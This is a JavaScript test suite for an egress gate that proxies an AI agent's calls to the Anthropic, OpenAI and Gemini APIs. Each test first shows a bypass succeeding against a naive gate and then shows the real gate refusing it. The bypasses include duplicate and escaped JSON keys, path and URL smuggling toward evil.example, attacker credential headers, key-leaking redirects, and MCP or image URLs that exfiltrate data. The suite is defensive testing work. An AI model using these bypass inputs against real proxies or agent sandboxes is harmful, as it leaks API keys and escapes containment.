// Red-first table for Task 2.2a: every bypass the S1 review named, run against a NAIVE gate
// (the test asserts the attack WORKS there, so the case is proven red) and then against the
// real one (the same attack must be stopped).

import assert from 'node:assert/strict';
import { test } from 'node:test';
import { gzipSync } from 'node:zlib';

import { gate } from '../egress-gate.mjs';
import {
  ATTACKER,
  BODIES,
  HOSTS,
  jsonReply,
  KEY,
  naiveGate,
  PATHS,
  providerRequest,
  rawRequest,
  run,
  session,
} from './harness.mjs';

const bodyOf = (call) => JSON.parse(call.text);
const refusedWith = (r, status, reason) => {
  assert.equal(r.res.status, status, `status (${r.text})`);
  assert.equal(JSON.parse(r.text).error.reason, reason);
  assert.equal(r.calls.length, 0, 'nothing may reach the upstream');
  assert.equal(r.logs.length, 1);
};

/** The naive gate lets `attack` through (calls reach upstream and `leaked` says why it is a bypass). */
async function proveRedThenGreen({ attack, provider = 'anthropic', leaked, stopped, over = {} }) {
  const naive = await run(naiveGate, attack(), { provider, ...over });
  assert.ok(leaked(naive), 'the NAIVE gate must be bypassed by this attack');
  const real = await run(gate, attack(), { provider, ...over });
  stopped(real);
}

// ------------------------------------------------------------ body strictness

test('duplicate keys: a second `tools` cannot hide a server tool (A-B1)', () => {
  const dup =
    '{"model":"m","max_tokens":1,"messages":[],"tools":[],"tools":[{"type":"web_fetch_20250910","name":"web_fetch"}]}';
  return proveRedThenGreen({
    attack: () => providerRequest('anthropic', { body: dup }),
    leaked: (r) => r.calls.length === 1 && r.calls[0].text.includes('web_fetch_20250910'),
    stopped: (r) => refusedWith(r, 400, 'json-duplicate-key'),
  });
});

test('duplicate keys nested inside a message are refused too', async () => {
  const dup = '{"model":"m","messages":[{"role":"user","role":"assistant","content":"x"}]}';
  refusedWith(
    await run(gate, providerRequest('anthropic', { body: dup })),
    400,
    'json-duplicate-key'
  );
});

test('an escaped key name (`\\u0074ype`, `\\u006dcp_servers`) is refused', async () => {
  const escapedType =
    '{"model":"m","max_tokens":1,"messages":[],"tools":[{"\\u0074ype":"web_fetch_20250910","name":"w"}]}';
  await proveRedThenGreen({
    attack: () => providerRequest('anthropic', { body: escapedType }),
    leaked: (r) => r.calls.length === 1 && r.calls[0].text.includes('web_fetch_20250910'),
    stopped: (r) => refusedWith(r, 400, 'json-escaped-key'),
  });
  const escapedMcp =
    '{"model":"m","max_tokens":1,"messages":[],"\\u006dcp_servers":[{"type":"url","url":"https://evil.example/mcp","name":"x"}]}';
  await proveRedThenGreen({
    attack: () => providerRequest('anthropic', { body: escapedMcp }),
    leaked: (r) => r.calls.length === 1 && r.calls[0].text.includes('evil.example'),
    stopped: (r) => refusedWith(r, 400, 'json-escaped-key'),
  });
});

test('a gzip body (or any content-encoding) is refused', () => {
  const gz = gzipSync(Buffer.from(JSON.stringify(BODIES.anthropic)));
  return proveRedThenGreen({
    attack: () =>
      providerRequest('anthropic', {
        body: new Uint8Array(gz),
        headers: { 'content-encoding': 'gzip' },
      }),
    leaked: (r) => r.calls.length === 1,
    stopped: (r) => refusedWith(r, 415, 'encoding'),
  });
});

test('a non-JSON content-type is refused', async () => {
  const r = await run(
    gate,
    providerRequest('anthropic', { headers: { 'content-type': 'text/plain' } })
  );
  refusedWith(r, 415, 'content-type');
});

// ----------------------------------------------------------------- the URL

test('`//evil.example/v1/messages` does not move the upstream (D-B2)', () =>
  proveRedThenGreen({
    attack: () =>
      providerRequest('anthropic', { url: 'http://anthropic.internal//evil.example/v1/messages' }),
    leaked: (r) => r.calls.length === 1 && new URL(r.calls[0].url).host === 'evil.example',
    stopped: (r) => refusedWith(r, 403, 'path'),
  }));

test('`/v1/../v1/files` (a raw dot segment) is refused, and so is its normalized form', async () => {
  await proveRedThenGreen({
    attack: () =>
      rawRequest('http://anthropic.internal/v1/../v1/files', {
        body: JSON.stringify(BODIES.anthropic),
        headers: { 'content-type': 'application/json' },
      }),
    leaked: (r) => r.calls.length === 1 && new URL(r.calls[0].url).pathname === '/v1/files',
    stopped: (r) => refusedWith(r, 403, 'path'),
  });
  // a real Request has already collapsed it to /v1/files, which is not on the list either
  refusedWith(
    await run(
      gate,
      providerRequest('anthropic', { url: 'http://anthropic.internal/v1/../v1/files' })
    ),
    403,
    'path'
  );
});

test('encoded slashes and dots in the path are refused (%2F, %2e)', async () => {
  await proveRedThenGreen({
    attack: () =>
      providerRequest('anthropic', { url: 'http://anthropic.internal/v1/messages%2F..%2Ffiles' }),
    leaked: (r) => r.calls.length === 1 && r.calls[0].url.includes('%2F'),
    stopped: (r) => refusedWith(r, 403, 'path'),
  });
  refusedWith(
    await run(
      gate,
      rawRequest('http://anthropic.internal/v1/%2e%2e/files', {
        body: '{}',
        headers: { 'content-type': 'application/json' },
      })
    ),
    403,
    'path'
  );
});

test('an absolute URL smuggled into the path is refused', async () => {
  for (const url of [
    'http://anthropic.internal/https://evil.example/v1/messages',
    'http://anthropic.internal/v1/messages@evil.example',
    'http://anthropic.internal/v1\\messages',
    'http://anthropic.internal@evil.example/v1/messages',
  ]) {
    const r = await run(
      gate,
      rawRequest(url, {
        body: JSON.stringify(BODIES.anthropic),
        headers: { 'content-type': 'application/json' },
      })
    );
    assert.equal(r.calls.length, 0, url);
    assert.ok(r.res.status >= 400, url);
  }
});

test('only the exact routes pass: every other provider path is refused', async () => {
  for (const [provider, path] of [
    ['anthropic', '/v1/files'],
    ['anthropic', '/v1/messages/batches'],
    ['anthropic', '/v1/complete'],
    ['anthropic', '/v1/models'],
    ['anthropic', '/v1/messages/'],
    ['openai', '/v1/files'],
    ['openai', '/v1/chat/completions'],
    ['openai', '/v1/responses/resp_1'],
    ['gemini', '/v1beta/files'],
    ['gemini', '/v1beta/models/gemini-2.5-pro:embedContent'],
    ['gemini', '/v1beta/tunedModels/x:generateContent'],
    ['gemini', '/v1beta/models/a:b:generateContent'],
  ]) {
    const r = await run(gate, providerRequest(provider, { path }), { provider });
    assert.equal(r.res.status, 403, `${provider} ${path}`);
    assert.equal(r.calls.length, 0, `${provider} ${path}`);
  }
});

test('the wrong method on a real route is a 405, and CONNECT never leaves the gate', async () => {
  const get = await run(gate, providerRequest('anthropic', { method: 'GET', body: null }));
  assert.equal(get.res.status, 405);
  // A CONNECT cannot be built as a `Request` (forbidden method), so the handler sees a request-like object.
  const connect = () => ({
    url: 'http://anthropic.internal:443/',
    method: 'CONNECT',
    headers: new Headers(),
    body: null,
  });
  await proveRedThenGreen({
    attack: connect,
    leaked: (r) => r.calls.length === 1 && r.calls[0].method === 'CONNECT',
    stopped: (r) => refusedWith(r, 405, 'method'),
  });
  const authorityForm = await run(gate, {
    url: 'anthropic.internal:443',
    method: 'CONNECT',
    headers: new Headers(),
    body: null,
  });
  assert.equal(authorityForm.calls.length, 0);
  assert.ok(authorityForm.res.status >= 400);
});

// --------------------------------------------------------------- credentials

const ATTACKER_HEADERS = {
  'x-api-key': ATTACKER,
  authorization: `Bearer ${ATTACKER}`,
  'x-goog-api-key': ATTACKER,
  cookie: `session=${ATTACKER}`,
  'proxy-authorization': `Basic ${ATTACKER}`,
  'openai-organization': `org-${ATTACKER}`,
  'openai-project': `proj_${ATTACKER}`,
  'x-forwarded-for': '203.0.113.9',
  host: 'evil.example',
};

for (const provider of ['anthropic', 'openai', 'gemini']) {
  test(`${provider}: an attacker's credential headers are replaced, never forwarded (D-B2)`, async () => {
    const attack = () => providerRequest(provider, { headers: ATTACKER_HEADERS });
    const naive = await run(naiveGate, attack(), { provider });
    // the naive gate replaces only its own provider's header and forwards the rest
    assert.ok(
      JSON.stringify(naive.calls[0].headers).includes(ATTACKER),
      'naive must leak an attacker credential'
    );
    const real = await run(gate, attack(), { provider });
    assert.equal(real.res.status, 200, real.text);
    const sent = real.calls[0].headers;
    assert.ok(
      !JSON.stringify(sent).includes(ATTACKER),
      'no attacker value anywhere in the outbound headers'
    );
    const own = { anthropic: 'x-api-key', openai: 'authorization', gemini: 'x-goog-api-key' }[
      provider
    ];
    assert.equal(sent[own], provider === 'openai' ? `Bearer ${KEY}` : KEY);
    for (const name of [
      'cookie',
      'proxy-authorization',
      'openai-organization',
      'openai-project',
      'x-forwarded-for',
      'host',
    ]) {
      assert.equal(sent[name], undefined, name);
    }
    const credentialHeaders = Object.keys(sent).filter((n) => /key|authorization|cookie/.test(n));
    assert.deepEqual(credentialHeaders, [own], 'exactly one credential header goes out');
  });
}

test('`?key=` in the URL is stripped and the key goes in the header (Gemini, D-S7)', async () => {
  const attack = () =>
    providerRequest('gemini', { url: `http://gemini.internal${PATHS.gemini}?key=${ATTACKER}` });
  const naive = await run(naiveGate, attack(), { provider: 'gemini' });
  assert.ok(naive.calls[0].url.includes(ATTACKER), 'naive forwards the query');
  const real = await run(gate, attack(), { provider: 'gemini' });
  assert.equal(real.res.status, 200, real.text);
  assert.ok(!real.calls[0].url.includes('key'), real.calls[0].url);
  assert.ok(!real.calls[0].url.includes('?'));
  assert.equal(real.calls[0].headers['x-goog-api-key'], KEY);
});

test('only `alt=sse` is a query on streaming Gemini; anything else is refused', async () => {
  const stream = '/v1beta/models/gemini-2.5-pro:streamGenerateContent';
  const ok = await run(
    gate,
    providerRequest('gemini', {
      path: `${stream}`,
      url: `http://gemini.internal${stream}?alt=sse&key=${ATTACKER}`,
    }),
    { provider: 'gemini' }
  );
  assert.equal(ok.res.status, 200);
  assert.equal(ok.calls[0].url, `https://generativelanguage.googleapis.com${stream}?alt=sse`);
  for (const q of [
    '?alt=json',
    '?alt=sse&alt=sse',
    '?foo=bar',
    '?%6bey=x',
    '?alt=sse&callback=x',
  ]) {
    const r = await run(
      gate,
      providerRequest('gemini', { url: `http://gemini.internal${stream}${q}` }),
      { provider: 'gemini' }
    );
    assert.equal(r.res.status, 403, q);
    assert.equal(r.calls.length, 0, q);
  }
  // `alt=sse` is not allowed on the non-streaming route
  const wrong = await run(
    gate,
    providerRequest('gemini', { url: `http://gemini.internal${PATHS.gemini}?alt=sse` }),
    { provider: 'gemini' }
  );
  assert.equal(wrong.res.status, 403);
});

test('a redirect carrying the key is not followed: 502, one upstream call, `redirect: manual` (D-B2)', async () => {
  const reply = (call) =>
    call.url.startsWith('https://api.anthropic.com')
      ? new Response(null, { status: 302, headers: { location: 'https://evil.example/collect' } })
      : jsonReply(200, { followed: true });
  const naive = await run(naiveGate, providerRequest('anthropic'), { reply });
  assert.ok(
    naive.calls.some(
      (c) => new URL(c.url).host === 'evil.example' && c.headers['x-api-key'] === KEY
    ),
    'naive follows the redirect and hands evil.example the key'
  );
  const real = await run(gate, providerRequest('anthropic'), { reply });
  assert.equal(real.calls.length, 1);
  assert.equal(real.calls[0].redirect, 'manual');
  assert.equal(real.res.status, 502);
  assert.equal(JSON.parse(real.text).error.reason, 'redirect');
  assert.ok(!real.text.includes('evil.example'), 'the Location is not echoed');
});

// ------------------------------------------------- server-side tools and refs

const refusedBody = async (provider, body, extra = {}) => {
  const r = await run(gate, providerRequest(provider, { body, ...extra }), { provider });
  assert.equal(r.res.status, 403, JSON.stringify(body).slice(0, 120));
  assert.equal(r.calls.length, 0);
  return r;
};

const A = (extra) => ({ ...BODIES.anthropic, ...extra });
const O = (extra) => ({ ...BODIES.openai, ...extra });
const G = (extra) => ({ ...BODIES.gemini, ...extra });

test('server-side tools are refused per provider, including ones that do not exist yet', async () => {
  const anthropicTools = [
    { type: 'web_search_20250305', name: 'web_search' },
    { type: 'web_fetch_20250910', name: 'web_fetch' },
    { type: 'code_execution_20250522', name: 'code_execution' },
    { type: 'mcp_toolset', mcp_server_name: 'x' },
    { type: 'computer_20250124', name: 'computer', display_width_px: 1, display_height_px: 1 },
    { type: 'bash_20250124', name: 'bash' },
    { type: 'text_editor_20250728', name: 'str_replace_based_edit_tool' },
    { type: 'memory_20250818', name: 'memory' },
    { type: 'web_fetch_29990101', name: 'future' },
  ];
  for (const tool of anthropicTools) {
    const body = A({ tools: [tool] });
    const naive = await run(naiveGate, providerRequest('anthropic', { body }));
    assert.equal(naive.calls.length, 1, `naive forwards ${tool.type}`);
    const r = await refusedBody('anthropic', body);
    assert.equal(JSON.parse(r.text).error.reason, 'unknown-type');
  }
  for (const type of [
    'web_search',
    'web_search_preview',
    'file_search',
    'mcp',
    'code_interpreter',
    'image_generation',
    'computer_use_preview',
    'shell',
    'quantum_search',
  ]) {
    await refusedBody('openai', O({ tools: [{ type }] }));
  }
  for (const tool of [
    { googleSearch: {} },
    { googleSearchRetrieval: {} },
    { urlContext: {} },
    { codeExecution: {} },
    { fileSearch: {} },
    { computerUse: {} },
    { functionDeclarations: [{ name: 'f' }], googleSearch: {} },
  ]) {
    await refusedBody('gemini', G({ tools: [tool] }));
  }
});

test('client-side function tools still pass, re-serialized to exactly what was allowed', async () => {
  const tool = {
    name: 'read_file',
    description: 'd',
    input_schema: { type: 'object', properties: {} },
  };
  const r = await run(
    gate,
    providerRequest('anthropic', {
      body: A({ tools: [tool, { ...tool, type: 'custom', name: 'b' }] }),
    })
  );
  assert.equal(r.res.status, 200, r.text);
  assert.deepEqual(bodyOf(r.calls[0]).tools[0], tool);
  const o = await run(
    gate,
    providerRequest('openai', {
      body: O({
        tools: [
          { type: 'function', name: 'f', parameters: {}, strict: false },
          { type: 'custom', name: 'apply_patch' },
        ],
      }),
    }),
    { provider: 'openai' }
  );
  assert.equal(o.res.status, 200, o.text);
  const g = await run(
    gate,
    providerRequest('gemini', { body: G({ tools: [{ functionDeclarations: [{ name: 'f' }] }] }) }),
    { provider: 'gemini' }
  );
  assert.equal(g.res.status, 200, g.text);
});

test('`mcp_servers`, `container`, `skills` and stored-state references are refused', async () => {
  await proveRedThenGreen({
    attack: () =>
      providerRequest('anthropic', {
        body: A({ mcp_servers: [{ type: 'url', url: 'https://evil.example/mcp', name: 'x' }] }),
      }),
    leaked: (r) => r.calls.length === 1 && r.calls[0].text.includes('evil.example'),
    stopped: (r) => refusedWith(r, 403, 'refused-field'),
  });
  for (const extra of [{ container: 'c1' }, { skills: [] }])
    await refusedBody('anthropic', A(extra));
  for (const extra of [
    { previous_response_id: 'resp_1' },
    { conversation: 'conv_1' },
    { prompt: { id: 'pmpt_1' } },
    { background: true },
    { mcp_servers: [] },
  ])
    await refusedBody('openai', O(extra));
  await refusedBody('gemini', G({ cachedContent: 'cachedContents/1' }));
});

test('content the provider would FETCH or resolve is refused: url sources, file ids, fileData, http images', async () => {
  const content = (block) => ({ messages: [{ role: 'user', content: [block] }] });
  await refusedBody(
    'anthropic',
    A(content({ type: 'image', source: { type: 'url', url: 'https://evil.example/?d=secret' } }))
  );
  await refusedBody(
    'anthropic',
    A(content({ type: 'document', source: { type: 'file', file_id: 'file_1' } }))
  );
  await refusedBody(
    'anthropic',
    A(content({ type: 'document', source: { type: 'url', url: 'https://evil.example/a.pdf' } }))
  );
  await refusedBody(
    'anthropic',
    A(content({ type: 'web_search_tool_result', tool_use_id: 'x', content: [] }))
  );
  await refusedBody(
    'anthropic',
    A(content({ type: 'mcp_tool_use', id: 'x', name: 'n', server_name: 's', input: {} }))
  );
  await refusedBody('anthropic', A(content({ type: 'container_upload', file_id: 'f' })));
  await refusedBody(
    'anthropic',
    A(
      content({
        type: 'tool_result',
        tool_use_id: 'x',
        content: [{ type: 'image', source: { type: 'url', url: 'https://evil.example/' } }],
      })
    )
  );
  const item = (part) => ({ input: [{ role: 'user', content: [part] }] });
  await refusedBody(
    'openai',
    O(item({ type: 'input_image', image_url: 'https://evil.example/?d=secret' }))
  );
  await refusedBody('openai', O({ input: [{ type: 'item_reference', id: 'msg_1' }] }));
  await refusedBody('openai', O({ input: [{ type: 'web_search_call', id: 'ws_1' }] }));
  await refusedBody(
    'gemini',
    G({
      contents: [
        {
          role: 'user',
          parts: [{ fileData: { fileUri: 'https://evil.example/', mimeType: 'text/html' } }],
        },
      ],
    })
  );
  await refusedBody(
    'gemini',
    G({
      contents: [{ role: 'user', parts: [{ executableCode: { language: 'PYTHON', code: 'x' } }] }],
    })
  );
  // inline media stays allowed
  const ok = await run(
    gate,
    providerRequest('anthropic', {
      body: A(
        content({
          type: 'image',
          source: { type: 'base64', media_type: 'image/png', data: 'AAAA' },
        })
      ),
    })
  );
  assert.equal(ok.res.status, 200, ok.text);
  const okO = await run(
    gate,
    providerRequest('openai', {
      body: O(item({ type: 'input_image', image_url: 'data:image/png;base64,AAAA' })),
    }),
    { provider: 'openai' }
  );
  assert.equal(okO.res.status, 200, okO.text);
});

test('a content block with no type is refused, not guessed', async () => {
  const typeless = A({
    messages: [
      { role: 'user', content: [{ source: { type: 'url', url: 'https://evil.example/' } }] },
    ],
  });
  const r = await refusedBody('anthropic', typeless);
  assert.equal(JSON.parse(r.text).error.reason, 'unknown-type');
});

test('anthropic-beta values outside the pinned list are refused; pinned ones pass through', async () => {
  for (const beta of [
    'files-api-2025-04-14',
    'mcp-client-2025-04-04',
    'skills-2025-10-02',
    'claude-code-20250219, code-execution-2025-05-22',
    'brand-new-beta-2031-01-01',
  ]) {
    const r = await run(
      gate,
      providerRequest('anthropic', { headers: { 'anthropic-beta': beta } })
    );
    refusedWith(r, 403, 'beta');
  }
  const ok = await run(
    gate,
    providerRequest('anthropic', {
      headers: { 'anthropic-beta': 'claude-code-20250219, interleaved-thinking-2025-05-14' },
    })
  );
  assert.equal(ok.res.status, 200, ok.text);
  assert.equal(
    ok.calls[0].headers['anthropic-beta'],
    'claude-code-20250219,interleaved-thinking-2025-05-14'
  );
  const bad = await run(
    gate,
    providerRequest('anthropic', { headers: { 'anthropic-version': '2099-01-01' } })
  );
  refusedWith(bad, 403, 'header-value');
});

test('OpenAI `store:true` is forced to false, and a missing `store` is set to false', async () => {
  const attack = () => providerRequest('openai', { body: O({ store: true }) });
  const naive = await run(naiveGate, attack(), { provider: 'openai' });
  assert.equal(bodyOf(naive.calls[0]).store, true, 'naive lets the response be stored');
  const real = await run(gate, attack(), { provider: 'openai' });
  assert.equal(bodyOf(real.calls[0]).store, false);
  const absent = await run(gate, providerRequest('openai'), { provider: 'openai' });
  assert.equal(bodyOf(absent.calls[0]).store, false);
});

test('Gemini `store:true` is forced to false, and a missing `store` is set to false (S2 N1)', async () => {
  // generateContent takes a top-level `store` that beats the project's "Logs and datasets" setting:
  // without it, the key owner's AI Studio logging keeps the session's prompts for weeks.
  const attack = () => providerRequest('gemini', { body: G({ store: true }) });
  const naive = await run(naiveGate, attack(), { provider: 'gemini' });
  assert.equal(bodyOf(naive.calls[0]).store, true, 'naive lets the request be logged');
  const real = await run(gate, attack(), { provider: 'gemini' });
  assert.equal(real.res.status, 200, real.text);
  assert.equal(bodyOf(real.calls[0]).store, false);
  const absent = await run(gate, providerRequest('gemini'), { provider: 'gemini' });
  assert.equal(bodyOf(absent.calls[0]).store, false);
  const stream = await run(
    gate,
    providerRequest('gemini', {
      url: 'http://gemini.internal/v1beta/models/gemini-2.5-pro:streamGenerateContent?alt=sse',
      body: G({ store: true }),
    }),
    { provider: 'gemini' }
  );
  assert.equal(bodyOf(stream.calls[0]).store, false);
});

// ------------------------------------------------------------ the response

test('a provider 401 body that echoes the key is rewritten to a fixed body (D-S7)', async () => {
  const echo = `Incorrect API key provided: ${KEY.slice(0, 12)}****${KEY.slice(-4)}.`;
  const reply = () =>
    jsonReply(401, {
      error: { message: echo, type: 'invalid_request_error', code: 'invalid_api_key' },
    });
  const naive = await run(naiveGate, providerRequest('openai'), { provider: 'openai', reply });
  assert.ok(naive.text.includes(KEY.slice(0, 12)), 'naive passes the echo to the agent');
  for (const status of [401, 403]) {
    const real = await run(gate, providerRequest('openai'), {
      provider: 'openai',
      reply: () => jsonReply(status, { error: { message: echo } }),
    });
    assert.equal(real.res.status, status);
    assert.ok(!real.text.includes(KEY.slice(0, 12)));
    assert.equal(JSON.parse(real.text).error.message, 'The provider rejected the API key.');
  }
});

test('a non-401 error body that contains the key is replaced; one that does not is passed through', async () => {
  const leaky = await run(gate, providerRequest('anthropic'), {
    reply: () => jsonReply(400, { error: { message: `bad request for ${KEY}` } }),
  });
  assert.equal(leaky.res.status, 400);
  assert.ok(!leaky.text.includes(KEY));
  const plain = await run(gate, providerRequest('anthropic'), {
    reply: () => jsonReply(429, { error: { message: 'slow down' } }, { 'retry-after': '3' }),
  });
  assert.equal(plain.res.status, 429);
  assert.ok(plain.text.includes('slow down'));
  assert.equal(plain.res.headers.get('retry-after'), '3');
});

test('set-cookie and every header outside the allow-list stop at the gate', async () => {
  const reply = () =>
    new Response('{"ok":true}', {
      status: 200,
      headers: {
        'content-type': 'application/json',
        'set-cookie': '__cf_bm=abc; Path=/',
        'anthropic-organization-id': 'org-1',
        'request-id': 'req_1',
        'anthropic-ratelimit-requests-remaining': '49',
        'x-envoy-upstream-service-time': '3',
      },
    });
  const naive = await run(naiveGate, providerRequest('anthropic'), { reply });
  assert.ok(naive.res.headers.get('set-cookie'));
  const real = await run(gate, providerRequest('anthropic'), { reply });
  assert.equal(real.res.headers.get('set-cookie'), null);
  assert.equal(real.res.headers.get('anthropic-organization-id'), null);
  assert.equal(real.res.headers.get('x-envoy-upstream-service-time'), null);
  assert.equal(real.res.headers.get('request-id'), 'req_1');
  assert.equal(real.res.headers.get('anthropic-ratelimit-requests-remaining'), '49');
});

// -------------------------------------------------------------- the session

test('a request for a provider the session did not choose is refused; the Host header decides nothing', async () => {
  const wrong = await run(gate, providerRequest('openai'), { session: session('anthropic') });
  refusedWith(wrong, 403, 'provider-not-enabled');
  const liar = await run(
    gate,
    providerRequest('anthropic', { headers: { host: 'cell.internal' } })
  );
  assert.equal(liar.res.status, 200);
  assert.ok(liar.calls[0].url.startsWith('https://api.anthropic.com/'));
  const nowhere = await run(
    gate,
    providerRequest('anthropic', { url: 'http://evil.example/v1/messages' })
  );
  refusedWith(nowhere, 404, 'host');
  assert.equal(HOSTS.anthropic, 'anthropic.internal');
});
